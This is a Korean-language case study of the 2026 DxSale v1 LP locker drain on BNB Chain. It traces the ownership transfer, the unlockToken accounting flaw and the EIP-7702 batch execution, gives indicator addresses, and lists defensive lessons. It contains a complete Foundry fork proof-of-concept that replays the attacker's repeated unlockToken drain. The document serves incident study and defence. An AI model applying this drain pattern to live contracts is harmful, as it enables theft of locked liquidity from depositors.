# DxSale v1 LP Locker Drain 분석 및 Foundry PoC

> 학회 Web3 보안 활동에서 작성한 1Day Vulnerability Case Study를 공개 저장소용으로 정리한 한국어 분석 보고서다. 온체인 사실, 외부 리포트의 주장, 연구자 추정을 구분하고 대표 공격 직전 상태를 로컬 fork에서 검증했다.

이 문서는 DxSale v1 LP locker drain 사건을 1Day Vuln Case Study 관점에서 정리한 분석 리포트다. 목적은 실제 공격 실행이 아니라, 이미 발생한 트랜잭션을 로컬 fork에서 재현하고 취약점의 원인을 학습하는 것이다.

실제 메인넷 공격 트랜잭션 생성, 개인키 사용, 자금 이동은 절대 수행하지 않는다. 본 PoC는 Foundry 로컬 fork 환경에서만 동작한다.

---

## 0. 실행 방법

> 아래 명령은 보고서를 작성할 당시의 독립 Foundry 연구 환경 기준이다. 이 저장소에서는 원본 PoC를 [`research/academic-pocs/DxSale.t.sol`](../../research/academic-pocs/DxSale.t.sol)에 보존하며, 루트 CI가 자동 실행하는 정규화 테스트와 분리한다.

```bash
cd dxsale-poc
forge test -vvv
```

PoC는 기본값으로 public archive endpoint를 사용한다.

```solidity
string private constant DEFAULT_BSC_ARCHIVE_RPC = "https://bsc-mainnet.public.blastapi.io";
```

별도 archive RPC를 쓰려면 아래처럼 지정한다.

```bash
BSC_RPC_URL=https://your-bsc-archive-rpc.example forge test -vvv
```

주의: fork는 RPC 없이 동작하지 않는다. 다만 이 PoC는 코드 안에 public archive RPC fallback을 넣어두었기 때문에, 사용자가 직접 `BSC_RPC_URL`을 넣지 않아도 테스트가 실행될 수 있다. 일반 BNB Chain public RPC는 과거 블록 `101015196` 상태 조회에서 `missing trie node`가 날 수 있으므로 archive RPC가 필요하다.

---

## 1. 사건 식별

| 항목 | 내용 |
| --- | --- |
| 사건 | DxSale v1 LP locker drain |
| 체인 | BNB Chain |
| 필요한 RPC | BNB Chain archive RPC |
| 대표 공격 트랜잭션 | `0x437b26887ba03c08b7541a86e8eeda5e92a9059244fcf814c721dc13f2c1b303` |
| GoPlus 예시 drain 트랜잭션 | `0xb107f19af1a8ff90d19cbb40d935f8be5d79f5fb9b497824e4ed28b9e7555fe9` |
| LP removeLiquidity 예시 | `0xb0ee7388ab64f6bafc3b8734ccb7c7dc2bb409723d57c98dc132c8851e2c4459` |
| 대표 공격 블록 | `101015197` |
| PoC fork 블록 | `101015196` |
| Primary attacker / EIP-7702 delegated account | `0xC4574DDEF299e7E563971e200433e592EeaaFA69` |
| Victim locker | `0xEb3a9C56d963b971d320f889bE2fb8B59853e449` |
| Proxy 여부 | 프록시 아님. BscScan 기준 Exact Match verified 단일 컨트랙트 |
| 주요 LP 예시 | `0x180236948f6f9A30eB7bC3b794919DF151Bc3103` Cake-LP |
| 피해 규모 | 약 `$7.3M` drain 보고. GoPlus/Rekt는 추가 노출 약 `$15.5M`도 경고 |

피해 컨트랙트 `0xEb3a...e449`는 프록시가 아니므로 별도의 implementation address 분석은 필요 없다. 분석 대상은 verified source와 실제 trace에서 확인되는 delegated execution 및 token transfer 흐름이다.

---

## 2. 사실 / 추정 구분

### 온체인으로 확인한 사실

- `0x47BAcf935066b802EAA0067eC14AB035B24eB78b`가 primary locker `0xEb3a...e449`에 `transferOwnership(address)`를 호출했다.
- 해당 ownership transfer tx는 `0x23e331a81e496890c8f6147a672c6bc45cc2d2dd17547e72713b6ee070b38d41`이다.
- 블록은 `100449100`, 시간은 `2026-05-26 01:08:56 UTC`이다.
- calldata는 `0xf2fde38b` + `0xC4574DDEF299e7E563971e200433e592EeaaFA69`이다.
- 이벤트는 `OwnershipTransferred(0x47BA..., 0xC457...)`로 기록됐다.
- 공격 직전 fork 블록 `101015196`에서 primary locker owner는 `0xC457...FA69`였다.
- 대표 공격 트랜잭션에서 `0x11b432b4(131, 500, 0x180236...)` 형태의 batch 함수가 호출됐고, 결과적으로 `unlockToken(131)`이 반복 실행됐다.
- PoC에서 같은 블록 직전 상태를 fork하면 동일한 LP drain delta를 재현할 수 있다.

### 리포트 기반 정황 또는 추정

- GoPlus/Rekt는 공격자가 Bybit 출처로 보이는 104 BNB seed funding을 받았고, 이후 다수 Binance deposit address로 자금을 분산했다고 보고했다.
- GoPlus/Rekt는 80+ wallet hop 또는 obfuscation chain을 언급했다.
- eyeonchains가 공개한 텔레그램 캡처는 2025년 8월부터 “DxSale 내부 연결을 통해 legacy LP를 unlock해준다”는 서비스가 판매됐다는 정황을 제시한다.
- 기존 owner private key가 외부 탈취됐는지, 내부자 또는 전직 관계자가 권한을 사용했는지는 온체인만으로 확정할 수 없다. 이 부분은 “추정”으로만 다룬다.

---

## 3. 80+ 단계 은폐 흐름 해석

Rekt/GoPlus 계열 리포트는 “80+ successive wallet hops”, “80-hop obfuscation chain”이라는 표현을 사용한다. 이 표현은 primary locker에서 80번 ownership이 바뀌었다는 뜻으로 읽으면 부정확하다. 본 분석에서는 이를 다음처럼 해석한다.

```
관련 admin/manager 컨트랙트 ownership 이동
+ 중간 owner/relay wallet 사용
+ EIP-7702 delegated account 사용
+ drain 이후 aggregation wallet 및 거래소 deposit 분산
= 추적을 어렵게 만드는 다단계 operational obfuscation
```

### 중요한 정정: 269일 전 ownership 스크린샷

사용자가 제공한 스크린샷의 `269 days ago` 트랜잭션은 primary locker `0xEb3a...e449`가 아니라 관련 컨트랙트 `0x7100c01f668a5B407dB6A77821DDB035561F25B8`에 대한 ownership 이전이다.

해당 트랜잭션:

```
tx:    0x1b81f43b4507104f5e482a1cb9bda73296510aa497c7a3c9b44a43b95d8f0b6a
block: 59571677
from:  0x06842629170d420a1F29A2Bd8271AE7D8c3e860B
to:    0x7100c01f668a5B407dB6A77821DDB035561F25B8
call:  transferOwnership(0x7503d614a57CE6C0c008d87DE068dCCc0c47bbeb)
```

같은 블록에서 primary locker `0xEb3a...e449`의 owner는 여전히 `0x47BA...B78b`였다. 따라서 “269일 전에 primary locker가 곧바로 attacker에게 넘어갔다”는 설명은 정정이 필요하다.

다만 `0x7100...F25B8` 관련 ownership 흐름에는 의심스러운 중간 단계가 있다.

```
1. 0x068426...e860B
   -> 0x7100...F25B8.transferOwnership(0x7503...bbeb)

2. 0xC7a70...08CD
   -> 0x7503...bbeb.transferContractOwnership(0x7100...F25B8, 0xC7a70...08CD)
   -> 0x7100...F25B8 이벤트: OwnershipTransferred(0x7503..., 0xC7a70...)

3. 0xC7a70...08CD
   -> 0x7100...F25B8.transferOwnership(0x7503...bbeb)
```

여기서 `0x7503...bbeb`는 단순 EOA가 아니라 다른 컨트랙트의 ownership을 대신 넘길 수 있는 manager 성격의 컨트랙트로 보인다. 이 흐름은 “primary exploit primitive”는 아니지만, DxSale 계열 admin 권한이 여러 주소와 컨트랙트를 거쳐 이동했음을 보여주는 정황이다.

---

## 4. 권한 조작과 실제 취약점의 관계

이 사건을 이해할 때 가장 중요한 포인트는 “owner 권한”과 “반복 출금 취약점”을 구분하는 것이다.

### owner 권한이 한 일

`0x47BA...B78b`가 signed transaction으로 primary locker ownership을 `0xC457...FA69`에게 넘겼다. 이것이 권한 조작 또는 권한 장악의 핵심 온체인 증거다.

owner가 된 attacker는 다음과 같은 행동을 할 수 있었다.

- `transferOwnership`으로 ownership 유지 또는 이전
- `changeFees(1)`로 locker 생성 수수료를 거의 0에 가깝게 낮춤
- 소액 LP를 이용해 자신에게 유효한 lock position 생성
- 이후 `changeFees(10^36)`처럼 비정상적으로 높은 값으로 올려 타인의 신규 lock 생성을 막는 방식의 방해 가능

BlockSec는 대표 흐름에서 attacker가 owner privilege를 이용해 fee를 낮추고 `tokenId=131` lock position을 만든 뒤, 다시 fee를 매우 높였다고 설명한다.

### owner 권한이 직접 하지 않은 일

검증된 source 기준 `unlockToken(uint256)`은 `onlyOwner` 함수가 아니다. 즉 LP를 반복해서 뺀 직접 원인은 “owner만 호출 가능한 drain 함수”가 아니라 public `unlockToken()`의 상태 관리 결함이다.

따라서 정확한 프레이밍은 다음과 같다.

```
owner 권한 장악/이전:
  공격 준비와 수수료 조작을 쉽게 만든 operational enabler

unlockToken 상태 업데이트 누락:
  실제 LP 반복 출금을 가능하게 만든 exploit primitive
```

Rekt는 admin key 관점에서 “one admin key”를 강조하고, BlockSec는 `unlockToken`의 코드 결함을 강조한다. 둘은 충돌하는 설명이 아니라 서로 다른 계층을 설명한다.

---

## 5. Root Cause

취약점의 근본 원인은 `unlockToken(uint256)`이 lock 만기 조건을 `require`로 강제하지 않고, 출금 후 사용자의 `lockedAmount`를 0으로 만들지 않으며, 사용자의 개별 lock position 잔여량이 아니라 locker 컨트랙트의 전체 LP 잔고만 확인한 것이다. 그 결과 유효한 lock position을 가진 주소는 아직 만기 전인 position에서 `locked == true` 상태를 유지한 채 같은 `userLockerNumber`로 반복 호출할 수 있었고, 매번 동일한 `lockedAmount`가 컨트랙트 전체 LP 잔고에서 전송됐다.

핵심 취약 코드 구조:

```solidity
function unlockToken(uint256 userLockerNumber) public {
    require(DXLOCKERLP[msg.sender][userLockerNumber].exists);
    require(DXLOCKERLP[msg.sender][userLockerNumber].locked);

    uint256 payoutAmount =
        DXLOCKERLP[msg.sender][userLockerNumber].lockedAmount;

    if (block.timestamp > DXLOCKERLP[msg.sender][userLockerNumber].lockedTime) {
        DXLOCKERLP[msg.sender][userLockerNumber].locked = false;
    }

    require(
        IERC20(DXLOCKERLP[msg.sender][userLockerNumber].lpAddress)
            .balanceOf(address(this)) >= payoutAmount
    );

    IERC20(DXLOCKERLP[msg.sender][userLockerNumber].lpAddress)
        .transfer(msg.sender, payoutAmount);
}
```

문제 지점:

```solidity
if (block.timestamp > lockedTime) {
    locked = false;
}
```

이 코드는 “만기 전이면 revert”가 아니다. 만기 전이면 단순히 `locked = false` 처리를 건너뛰고, 아래 `transfer()`까지 그대로 진행한다. 즉, 아직 unlock 시간이 오지 않았을수록 오히려 `locked`가 계속 `true`로 남아 반복 호출이 가능해진다.

또한 출금 후 아래와 같은 처리가 없다.

```solidity
lockedAmount = 0;
```

따라서 다음 호출에서도 같은 `payoutAmount`가 다시 계산된다.

---

## 6. 대표 공격 흐름

최소 재현에 필요한 흐름만 정리하면 다음과 같다.

```mermaid
flowchart TD
    A["기존 primary locker owner<br/>0x47BA...B78b"] -->|"transferOwnership<br/>2026-05-26"| B["Attacker / EIP-7702 EOA<br/>0xC457...FA69"]

    B --> C["owner 권한 확보<br/>fee 조작 / lock position 준비"]
    C --> D["소액 LP lock position 생성<br/>DXLOCKERLP[attacker][131]"]

    B --> E["EIP-7702 delegated code<br/>0xef0100c2...e4718"]
    E --> F["batch selector 0x11b432b4<br/>(131, 500, LP)"]
    F --> G["DxSale.unlockToken(131)<br/>반복 호출"]

    G --> H{"unlockToken 로직 결함"}
    H -->|"만기 전이어도 revert 없음"| I["locked == true 유지"]
    H -->|"출금 후 lockedAmount 미차감"| J["같은 payoutAmount 재사용"]
    H -->|"전체 LP 잔고만 확인"| K["다른 예치 LP까지 drain 가능"]

    I --> L["Cake-LP가 locker에서 attacker로 반복 전송"]
    J --> L
    K --> L

    L --> M["PancakeSwap Router v2<br/>removeLiquidity"]
    M --> N["WBNB / underlying token 수령"]
    N --> O["aggregation wallet / relay / exchange deposit<br/>GoPlus-Rekt 보고: 80+ hop 추정"]
```

```
1. 기존 owner가 primary locker ownership을 attacker 주소로 이전
2. attacker는 owner 권한으로 lock fee를 조작
3. attacker는 소액 LP lock position을 생성
4. EIP-7702 delegated account 상태에서 batch 함수 실행
5. batch 함수가 unlockToken(tokenId)을 수백 회 반복 호출
6. locker는 매번 같은 lockedAmount를 attacker에게 transfer
7. attacker는 받은 Cake-LP를 PancakeSwap removeLiquidity로 해체
8. underlying token/WBNB를 aggregation wallet과 거래소 deposit 주소로 분산
```

대표 PoC 대상 흐름:

```
attacker: 0xC4574DDEF299e7E563971e200433e592EeaaFA69
locker:   0xEb3a9C56d963b971d320f889bE2fb8B59853e449
LP token: 0x180236948f6f9A30eB7bC3b794919DF151Bc3103
tokenId:  131
repeat:   500
single:   0.322826202340716365 LP
total:    161.4131011703581825 LP
```

> 원본 연구 노트에서는 반복 `unlockToken`과 LP 전송 이벤트를 보여주는 trace 캡처를 함께 검토했다. 공개 저장소에는 재현 가능한 트랜잭션 링크와 PoC assertion을 근거로 남긴다.

---

## 6-1. Trace 관점 Sequence Diagram

아래 그림은 대표 PoC에서 검증한 `tokenId=131`, `repeat=500` 흐름을 trace 관점으로 단순화한 것이다.

```mermaid
sequenceDiagram
    participant Owner as 기존 owner<br/>0x47BA...B78b
    participant Attacker as Attacker EOA<br/>0xC457...FA69
    participant Delegate as EIP-7702 delegated code
    participant Locker as DxSale v1 locker<br/>0xEb3a...e449
    participant LP as Cake-LP<br/>0x180236...3103
    participant Router as PancakeSwap Router v2

    Owner->>Locker: transferOwnership(0xC457...FA69)
    Note over Attacker,Locker: attacker가 owner가 됨<br/>이 자체가 drain primitive는 아님

    Attacker->>Locker: changeFees(1) / createLocker(...)
    Locker-->>Attacker: DXLOCKERLP[attacker][131] 생성

    Attacker->>Delegate: 0x11b432b4(131, 500, LP)

    loop 500회 반복
        Delegate->>Locker: unlockToken(131)
        Locker->>Locker: payoutAmount = lockedAmount
        Locker->>Locker: 만기 전이면 locked 상태 유지
        Locker->>LP: transfer(attacker, payoutAmount)
        LP-->>Attacker: Cake-LP 수령
    end

    Attacker->>LP: approve(Router, drained LP)
    Attacker->>Router: removeLiquidity(...)
    Router->>LP: transferFrom / burn
    Router-->>Attacker: WBNB + underlying token
```

---

## 6-2. 80+ 단계 은폐 레이어 그림

`80+ hop`은 취약점 실행 로직이라기보다 사전 권한 이동과 사후 자금 세탁/분산을 포함한 operational obfuscation으로 보는 것이 맞다.

```mermaid
flowchart LR
    A["관련 DxSale admin surface"] --> B["269일 전 관련 컨트랙트<br/>0x7100... ownership 이동"]
    B --> C["manager-like contract<br/>0x7503..."]
    C --> D["중간 owner / relay wallet<br/>0xC7a70... 등"]
    D --> E["primary locker owner handoff<br/>0x47BA... -> 0xC457..."]
    E --> F["EIP-7702 delegated execution"]
    F --> G["대량 unlockToken 반복"]
    G --> H["LP removeLiquidity"]
    H --> I["aggregation wallets"]
    I --> J["bridge / bot / exchange deposit<br/>GoPlus-Rekt 보고 기반 추정"]
```

---

## 7. EIP-7702의 역할

EIP-7702는 victim locker의 권한 검사를 우회한 것이 아니다. 공격자 EOA가 임시로 delegated code를 실행할 수 있게 만들어, 한 트랜잭션 안에서 반복 호출을 효율적으로 수행하게 만든 실행 인프라다.

대표 상태:

```
attacker address code at fork block:
0xef0100c2efbd94aedff1555b97ddcb216646dfc01e4718
```

이는 `0xC457...FA69`가 EIP-7702 delegation 상태였고, 위임 대상이 `0xc2efbD94aeDFf1555b97ddCb216646DFC01e4718`였음을 의미한다.

이 구조에서 중요한 점은 `msg.sender`가 계속 attacker 주소로 유지된다는 것이다.

```
0xC457...FA69
  -> delegated batch code 실행
  -> DxSale.unlockToken(131) 반복 호출
  -> DxSale 입장에서는 msg.sender == 0xC457...FA69
```

DxSale lock record는 `DXLOCKERLP[msg.sender][userLockerNumber]` 형태로 저장된다. 따라서 batch 실행 중에도 `msg.sender`가 attacker 주소로 유지되어야 `tokenId=131` position을 계속 사용할 수 있다.

EIP-7702 delegation setup 예시 트랜잭션:

```
0xe6d29d066a9dab541bc5d2ded34696513e777ca79e615e71f036c8bb6ac6ac06
```

> 원본 연구 노트에서는 EIP-7702 `authorizationList`와 delegated code 증거 캡처를 함께 검토했다. 공개 저장소에는 관련 트랜잭션과 fork 상태 설명을 근거로 남긴다.

---

## 8. Calldata / Selector 분석

### ownership transfer

```
selector: 0xf2fde38b
function: transferOwnership(address)
tx:       0x23e331a81e496890c8f6147a672c6bc45cc2d2dd17547e72713b6ee070b38d41
arg:      0xC4574DDEF299e7E563971e200433e592EeaaFA69
```

의미:

```
primary locker owner:
0x47BA...B78b -> 0xC457...FA69
```

### vulnerable unlock

```
selector: 0xdd2e0ac0
function: unlockToken(uint256)
arg:      userLockerNumber / tokenId
```

대표 PoC에서는 `tokenId=131`을 사용한다.

### attacker batch function

```
selector: 0x11b432b4
verified source: 없음
분석 방식: trace, calldata, local fork replay 기반 추정
```

대표 calldata decode:

```
arg0: 131
arg1: 500
arg2: 0x180236948f6f9A30eB7bC3b794919DF151Bc3103
```

추정 의미:

```
0x11b432b4(tokenId, repeatCount, lpToken)
=> unlockToken(tokenId)를 repeatCount만큼 반복 호출하고 대상 LP delta를 확인하는 batch 함수
```

### removeLiquidity 흐름

GoPlus trace 예시에서는 다음 순서가 확인된다.

```
Cake-LP.approve(PancakeSwap Router v2, amount)
PancakeSwap Router v2.removeLiquidity(tokenA, tokenB, liquidity, ...)
Cake-LP.transferFrom(attacker, pair, liquidity)
Cake-LP.burn(attacker)
WBNB.transfer(attacker, amount0)
GME.transfer(attacker, amount1)
```

이 단계는 `unlockToken` 취약점 자체가 아니라, 이미 받은 LP를 underlying asset으로 바꾸는 사후 현금화 단계다.

---

## 9. Foundry PoC 구성

테스트 파일:

```
test/DxSaleForkPoC.t.sol
```

핵심 상수:

```solidity
uint256 private constant FORK_BLOCK = 101_015_196;
uint256 private constant TOKEN_ID_131 = 131;
uint256 private constant BATCH_REPEAT_COUNT = 500;

uint256 private constant SINGLE_UNLOCK_AMOUNT = 322_826_202_340_716_365;
uint256 private constant EXPECTED_BATCH_DRAIN =
    SINGLE_UNLOCK_AMOUNT * BATCH_REPEAT_COUNT;

bytes4 private constant UNLOCK_TOKEN = 0xdd2e0ac0;
bytes4 private constant ATTACKER_BATCH_SELECTOR = 0x11b432b4;

address private constant ATTACKER =
    0xC4574DDEF299e7E563971e200433e592EeaaFA69;
address private constant DXSALE_V1_LOCKER =
    0xEb3a9C56d963b971d320f889bE2fb8B59853e449;
IERC20Like private constant CAKE_LP_BNBC_WBNB =
    IERC20Like(0x180236948f6f9A30eB7bC3b794919DF151Bc3103);
```

의미:

- `FORK_BLOCK`은 공격 직전 블록이다. 공격이 이미 반영된 상태가 아니라, 공격 직전 storage와 balance를 기준으로 재현한다.
- `TOKEN_ID_131`은 attacker 주소가 가진 lock position이다.
- `SINGLE_UNLOCK_AMOUNT`는 `unlockToken(131)` 1회 호출 시 이동하는 LP 양이다.
- `EXPECTED_BATCH_DRAIN`은 대표 batch에서 500회 반복됐을 때 기대되는 총 LP 이동량이다.

---

## 10. PoC 테스트 1: 직접 반복 unlock

```solidity
function testDirectUnlockTokenCanBeRepeatedOnSameLockPosition() external {
    _forkAndLabel();

    uint256 lockerBefore = CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);
    uint256 attackerBefore = CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER);

    _callUnlockToken131();
    _callUnlockToken131();

    uint256 attackerDelta =
        CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER) - attackerBefore;
    uint256 lockerDelta =
        lockerBefore - CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);

    require(
        attackerDelta == SINGLE_UNLOCK_AMOUNT * 2,
        "unexpected repeated unlock delta"
    );
    require(lockerDelta == attackerDelta, "locker/attacker deltas differ");
}
```

이 테스트는 EIP-7702 batch를 쓰지 않고, 취약점 자체만 검증한다.

```solidity
_callUnlockToken131();
_callUnlockToken131();
```

같은 `tokenId=131`에 대해 `unlockToken`을 2번 호출한다. 정상적인 locker라면 첫 출금 후 `lockedAmount`가 줄거나 `locked` 상태가 바뀌어 두 번째 호출이 실패해야 한다. 하지만 실제 컨트랙트에서는 두 번째 호출도 성공하고, attacker balance가 `SINGLE_UNLOCK_AMOUNT * 2`만큼 증가한다.

내부 호출:

```solidity
function _callUnlockToken131() private {
    vm.prank(ATTACKER);
    (bool ok, bytes memory ret) =
        DXSALE_V1_LOCKER.call(abi.encodeWithSelector(UNLOCK_TOKEN, TOKEN_ID_131));
    require(ok, _revertMessage(ret));
}
```

`vm.prank(ATTACKER)`는 Foundry 로컬 fork에서만 `msg.sender`를 attacker 주소로 바꾸는 cheatcode다. 실제 개인키를 사용하거나 메인넷 트랜잭션을 보내는 것이 아니다.

---

## 11. PoC 테스트 2: 대표 EIP-7702 batch 재생

```solidity
function testReplayRepresentative7702BatchDrain() external {
    _forkAndLabel();

    uint256 lockerBefore = CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);
    uint256 attackerBefore = CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER);

    vm.prank(ATTACKER);
    (bool ok, bytes memory ret) = ATTACKER.call(
        abi.encodeWithSelector(
            ATTACKER_BATCH_SELECTOR,
            TOKEN_ID_131,
            BATCH_REPEAT_COUNT,
            address(CAKE_LP_BNBC_WBNB)
        )
    );
    require(ok, _revertMessage(ret));

    uint256 attackerDelta =
        CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER) - attackerBefore;
    uint256 lockerDelta =
        lockerBefore - CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);

    require(attackerDelta == EXPECTED_BATCH_DRAIN, "unexpected batch drain delta");
    require(lockerDelta == attackerDelta, "locker/attacker deltas differ");
}
```

핵심 줄:

```solidity
ATTACKER.call(
    abi.encodeWithSelector(
        ATTACKER_BATCH_SELECTOR,
        TOKEN_ID_131,
        BATCH_REPEAT_COUNT,
        address(CAKE_LP_BNBC_WBNB)
    )
);
```

일반적으로 EOA에 call을 보내면 실행할 코드가 없다. 하지만 공격 시점의 `0xC457...FA69`는 EIP-7702 delegated code 상태였기 때문에, 로컬 fork에서도 해당 주소에 위임 코드가 있는 것처럼 실행된다. 이 덕분에 실제 대표 트랜잭션의 batch selector `0x11b432b4`를 그대로 재생할 수 있다.

검증식:

```solidity
require(attackerDelta == EXPECTED_BATCH_DRAIN, "unexpected batch drain delta");
require(lockerDelta == attackerDelta, "locker/attacker deltas differ");
```

attacker가 받은 LP 증가량과 locker에서 빠진 LP 감소량이 정확히 같고, 그 값이 `0.322826202340716365 * 500`인지 확인한다.

### POC

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function label(address account, string calldata label_) external;
    function prank(address msgSender) external;
}

interface IERC20Like {
    function balanceOf(address account) external view returns (uint256);
}

contract DxSaleForkPoCTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    string private constant DEFAULT_BSC_ARCHIVE_RPC = "https://bsc-mainnet.public.blastapi.io";

    uint256 private constant FORK_BLOCK = 101_015_196;
    uint256 private constant TOKEN_ID_131 = 131;
    uint256 private constant BATCH_REPEAT_COUNT = 500;

    uint256 private constant SINGLE_UNLOCK_AMOUNT = 322_826_202_340_716_365;
    uint256 private constant EXPECTED_BATCH_DRAIN = SINGLE_UNLOCK_AMOUNT * BATCH_REPEAT_COUNT;

    bytes4 private constant UNLOCK_TOKEN = 0xdd2e0ac0; // unlockToken(uint256)
    bytes4 private constant ATTACKER_BATCH_SELECTOR = 0x11b432b4;

    address private constant ATTACKER = 0xC4574DDEF299e7E563971e200433e592EeaaFA69;
    address private constant DXSALE_V1_LOCKER = 0xEb3a9C56d963b971d320f889bE2fb8B59853e449;
    IERC20Like private constant CAKE_LP_BNBC_WBNB = IERC20Like(0x180236948f6f9A30eB7bC3b794919DF151Bc3103);

    function testDirectUnlockTokenCanBeRepeatedOnSameLockPosition() external {
        _forkAndLabel();

        uint256 lockerBefore = CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);
        uint256 attackerBefore = CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER);

        _callUnlockToken131();
        _callUnlockToken131();

        uint256 attackerDelta = CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER) - attackerBefore;
        uint256 lockerDelta = lockerBefore - CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);

        require(attackerDelta == SINGLE_UNLOCK_AMOUNT * 2, "unexpected repeated unlock delta");
        require(lockerDelta == attackerDelta, "locker/attacker deltas differ");
    }

    function testReplayRepresentative7702BatchDrain() external {
        _forkAndLabel();

        uint256 lockerBefore = CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);
        uint256 attackerBefore = CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = ATTACKER.call(
            abi.encodeWithSelector(ATTACKER_BATCH_SELECTOR, TOKEN_ID_131, BATCH_REPEAT_COUNT, address(CAKE_LP_BNBC_WBNB))
        );
        require(ok, _revertMessage(ret));

        uint256 attackerDelta = CAKE_LP_BNBC_WBNB.balanceOf(ATTACKER) - attackerBefore;
        uint256 lockerDelta = lockerBefore - CAKE_LP_BNBC_WBNB.balanceOf(DXSALE_V1_LOCKER);

        require(attackerDelta == EXPECTED_BATCH_DRAIN, "unexpected batch drain delta");
        require(lockerDelta == attackerDelta, "locker/attacker deltas differ");
    }

    function _callUnlockToken131() private {
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = DXSALE_V1_LOCKER.call(abi.encodeWithSelector(UNLOCK_TOKEN, TOKEN_ID_131));
        require(ok, _revertMessage(ret));
    }

    function _forkAndLabel() private {
        vm.createSelectFork(vm.envOr("BSC_RPC_URL", DEFAULT_BSC_ARCHIVE_RPC), FORK_BLOCK);
        vm.label(ATTACKER, "DxSale attacker / EIP-7702 delegated account");
        vm.label(DXSALE_V1_LOCKER, "DxSale v1 locker");
        vm.label(address(CAKE_LP_BNBC_WBNB), "Cake-LP BNBC/WBNB");
    }

    function _revertMessage(bytes memory ret) private pure returns (string memory) {
        if (ret.length < 68) return "call reverted";
        assembly {
            ret := add(ret, 0x04)
        }
        return abi.decode(ret, (string));
    }
}

```

---

## 12. 공격 논리 요약

```java
attacker가 owner가 됨
  -> 이것만으로 drain이 자동 발생하지는 않음

owner 권한으로 fee 조작 및 lock position 준비
  -> 소액 LP position을 경제적으로 만들 수 있음

unlockToken은 public 함수
  -> onlyOwner가 아니므로 lock position 소유자라면 호출 가능

unlockToken은 만기 전 호출을 revert하지 않음
  -> locked 상태가 true로 유지됨

unlockToken은 lockedAmount를 0으로 만들지 않음
  -> 같은 amount가 매번 다시 payoutAmount가 됨

locker는 개별 position 잔여량이 아니라 전체 LP 잔고만 체크
  -> 다른 프로젝트들이 맡겨둔 같은 LP token 잔고까지 빠져나감

EIP-7702 batch로 수백 회 반복
  -> 단일 흐름에서 대량 drain 가능
```

---

## 13. GoPlus IOC 반영

### Exploited / at-risk lockers

```
Primary exploited locker:
0xeb3a9c56d963b971d320f889be2fb8b59853e449

Additional at-risk lockers reported by GoPlus/Rekt:
0x81E0eF68e103Ee65002d3Cf766240eD1c070334d
0x2D045410f002A95EFcEE67759A92518fA3FcE677
0x5b5e94485c9628793B01A38762921Dc37B6829b6
```

### Key addresses

```
Original owner:
0x47BAcf935066b802EAA0067eC14AB035B24eB78b

Primary attacker / EIP-7702 delegated account:
0xC4574DDEF299e7E563971e200433e592EeaaFA69

Related 269-day ownership target:
0x7100c01f668a5B407dB6A77821DDB035561F25B8

Related manager-like contract:
0x7503d614a57CE6C0c008d87DE068dCCc0c47bbeb
```

### EIP-7702 delegator / delegated contracts

```
0x74Ad1Ef17Fbb3e494c31c72F7ec730A27FEf0310
0x996521B5Bb2bbF34764d89932f0Ea206e6A3A388
0xd6c7d6b19b9c05E8591542a13D297047C362d268
0xA0795423A2647eC750fEA5cAD3B709cFe7C814be
0xc2efbD94aeDFf1555b97ddCb216646DFC01e4718
```

### Aggregation / relay wallets reported

```
0x47F80D09d1Bd0BB675ac627BDC1d1244731F66bf
0xF19acAD8EDCd733A8bF9175C93da9AB660afC747
0xb71c1C2A0cD7A88f1317f9A996e4d121E7db5E92
0x4c5ee9703653C8e7725C65593bff372655e0453C
```

---

## 14. 방어 관점 교훈

- Legacy locker 컨트랙트는 “오래 문제 없었다”는 이유로 안전하다고 볼 수 없다.
- user fund custody 컨트랙트의 owner 권한은 multisig, timelock, emergency pause, public monitoring이 필요하다.
- `transferOwnership`, `changeFees`, 대량 `unlockToken`, EIP-7702 delegated code 생성은 별도 alert rule로 감시해야 한다.
- time-locker 함수는 반드시 `require(block.timestamp >= unlockTime)`로 만기를 강제해야 한다.
- 출금 후에는 `lockedAmount = 0` 또는 position별 remaining accounting을 먼저 업데이트하고 transfer해야 한다.
- shared balance 컨트랙트는 `balanceOf(address(this))`만으로 개별 사용자의 출금 가능성을 판단하면 안 된다.
- EIP-7702는 공격 원인이 아니라 scale amplifier로 봐야 한다. 권한 이전, 상태 업데이트 누락, 반복 호출 가능성이 결합될 때 피해 규모를 키운다.

---

## 15. 결론

DxSale v1 사건은 단순한 “private key leak”이나 단순한 “code bug” 중 하나로만 설명하면 부족하다. 온체인상 확실한 권한 이동은 `0x47BA...B78b -> 0xC457...FA69` ownership transfer이며, 이것이 fee 조작과 공격 준비를 가능하게 했다. 그러나 실제 LP가 반복적으로 빠져나간 직접 원인은 `unlockToken(uint256)`의 상태 업데이트 결함이다.

정리하면 다음과 같다.

```
admin key / ownership control failure
+ weak operational monitoring
+ unlockToken accounting bug
+ EIP-7702 batch execution
+ post-drain wallet hop and exchange cash-out
= DxSale v1 LP locker mass drain
```

80+ 단계 은폐는 취약점 자체가 아니라 공격 전후 추적을 어렵게 만든 operational layer다. primary locker의 직접 ownership 이전은 2026-05-26에 발생했고, 사용자가 제시한 269일 전 스크린샷은 primary locker가 아닌 관련 컨트랙트 `0x7100...F25B8`에 대한 이전으로 보는 것이 정확하다.

---

## 16. 참고 자료

- Rekt, DxSale - Rekt: https://rekt.news/ko/dxsale-rekt
